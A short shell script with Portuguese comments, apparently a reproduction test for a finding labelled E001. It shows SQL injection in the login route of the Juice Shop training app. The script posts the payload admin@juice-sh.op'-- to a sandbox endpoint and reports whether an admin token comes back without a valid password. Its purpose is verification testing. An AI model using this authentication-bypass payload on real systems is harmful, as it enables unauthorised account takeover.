#!/bin/sh
# E001 — SQL injection no login (routes/login.ts:14): email interpolado cru em
# sequelize.query. Payload `admin@juice-sh.op'--` comenta a checagem de senha e
# autentica como admin sem conhecer a credencial.
#
# exit 0 = vuln reproduzida (token emitido sem senha valida)
# exit 3 = ataque chegou mas a defesa resistiu (sem token / 401)
# exit 2 = falha de preparacao
set -u

BASE="${SANDBOX_BASE_URL:?SANDBOX_BASE_URL ausente}"

# Payload de injecao: fecha a aspa do email e comenta o resto do WHERE (senha).
PAYLOAD='{"email":"admin@juice-sh.op'"'"'--","password":"wrong-password-not-real"}'

echo "== Requisicao de ataque =="
echo "POST ${BASE}/rest/user/login"
echo "body: ${PAYLOAD}"
echo

RESP="$(curl -s -m 60 -w '\n%{http_code}' \
  -H 'Content-Type: application/json' \
  --data-binary "${PAYLOAD}" \
  "${BASE}/rest/user/login")" || { echo "curl falhou"; exit 2; }

CODE="$(printf '%s' "${RESP}" | tail -n1)"
BODY="$(printf '%s' "${RESP}" | sed '$d')"

echo "== Resposta =="
echo "HTTP ${CODE}"
echo "${BODY}"
echo

TOKEN="$(printf '%s' "${BODY}" | jq -r '.authentication.token // empty' 2>/dev/null)"
UMAIL="$(printf '%s' "${BODY}" | jq -r '.authentication.umail // empty' 2>/dev/null)"

if [ "${CODE}" = "200" ] && [ -n "${TOKEN}" ]; then
  echo "== VULNERAVEL =="
  echo "Autenticado sem senha valida via SQLi. umail=${UMAIL}"
  echo "token (prefixo): $(printf '%s' "${TOKEN}" | cut -c1-32)..."
  exit 0
fi

echo "== Defesa resistiu (sem token) =="
exit 3
